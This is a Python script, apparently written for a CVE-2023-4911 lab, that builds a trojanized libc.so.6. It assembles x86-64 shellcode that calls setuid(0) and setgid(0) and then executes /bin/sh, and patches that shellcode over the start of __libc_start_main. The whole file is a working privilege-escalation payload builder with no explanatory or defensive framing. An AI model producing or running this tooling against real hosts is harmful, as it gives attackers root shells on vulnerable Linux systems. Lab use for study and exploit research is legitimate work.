#!/usr/bin/env python3
"""Build a patched glibc image for the container-local CVE-2023-4911 lab."""

from __future__ import annotations

import pathlib
import re
import subprocess
import tempfile

LIBC_PATH = pathlib.Path("/lib/x86_64-linux-gnu/libc.so.6")
OUTPUT_PATH = pathlib.Path("./libc.so.6")

SHELLCODE_ASSEMBLY = r"""
.global _start
.section .text
_start:
    xor %rdi, %rdi
    mov $105, %rax
    syscall
    xor %rdi, %rdi
    mov $106, %rax
    syscall
    jmp get_path
run_shell:
    pop %rdi
    push $0
    push %rdi
    mov %rsp, %rsi
    xor %rdx, %rdx
    mov $59, %rax
    syscall
get_path:
    call run_shell
    .asciz "/bin/sh"
"""


def symbol_virtual_address(path: pathlib.Path, symbol: str) -> int:
    output = subprocess.check_output(["nm", "-D", str(path)], text=True)
    for line in output.splitlines():
        fields = line.split()
        if len(fields) >= 3 and fields[-1].split("@", 1)[0] == symbol:
            return int(fields[0], 16)
    raise RuntimeError(f"Could not locate {symbol} in {path}")


def virtual_to_file_offset(path: pathlib.Path, address: int) -> int:
    output = subprocess.check_output(["readelf", "-lW", str(path)], text=True)
    for line in output.splitlines():
        fields = line.split()
        if not fields or fields[0] != "LOAD" or len(fields) < 6:
            continue
        file_offset = int(fields[1], 16)
        virtual_address = int(fields[2], 16)
        file_size = int(fields[4], 16)
        if virtual_address <= address < virtual_address + file_size:
            return file_offset + address - virtual_address
    raise RuntimeError(f"Could not map symbol address 0x{address:x} to a file offset")


def assemble_shellcode(directory: pathlib.Path) -> bytes:
    source = directory / "shellcode.S"
    object_file = directory / "shellcode.o"
    binary_file = directory / "shellcode.bin"
    source.write_text(SHELLCODE_ASSEMBLY, encoding="utf-8")
    subprocess.run(["as", "--64", "-o", str(object_file), str(source)], check=True)
    subprocess.run(
        ["objcopy", "-O", "binary", "-j", ".text", str(object_file), str(binary_file)],
        check=True,
    )
    shellcode = binary_file.read_bytes()
    if not shellcode or len(shellcode) > 0x80:
        raise RuntimeError(f"Unexpected shellcode length: {len(shellcode)}")
    return shellcode


def main() -> None:
    if not LIBC_PATH.is_file():
        raise SystemExit(f"Missing target libc: {LIBC_PATH}")

    address = symbol_virtual_address(LIBC_PATH, "__libc_start_main")
    offset = virtual_to_file_offset(LIBC_PATH, address)
    data = bytearray(LIBC_PATH.read_bytes())
    if offset < 0 or offset + 0x10 > len(data):
        raise SystemExit("Resolved __libc_start_main offset is outside libc")

    with tempfile.TemporaryDirectory(prefix="twomillion-shellcode-") as temporary:
        shellcode = assemble_shellcode(pathlib.Path(temporary))

    original = bytes(data[offset : offset + 0x10])
    if len(original) != 0x10:
        raise SystemExit("Could not read the original function prologue")
    if data.find(original) < 0:
        raise SystemExit("The resolved function prologue is not present in libc")

    data[offset : offset + len(shellcode)] = shellcode
    OUTPUT_PATH.write_bytes(data)
    print(
        f"Prepared {OUTPUT_PATH} from {LIBC_PATH}: "
        f"symbol=0x{address:x}, offset=0x{offset:x}, shellcode={len(shellcode)} bytes"
    )


if __name__ == "__main__":
    main()
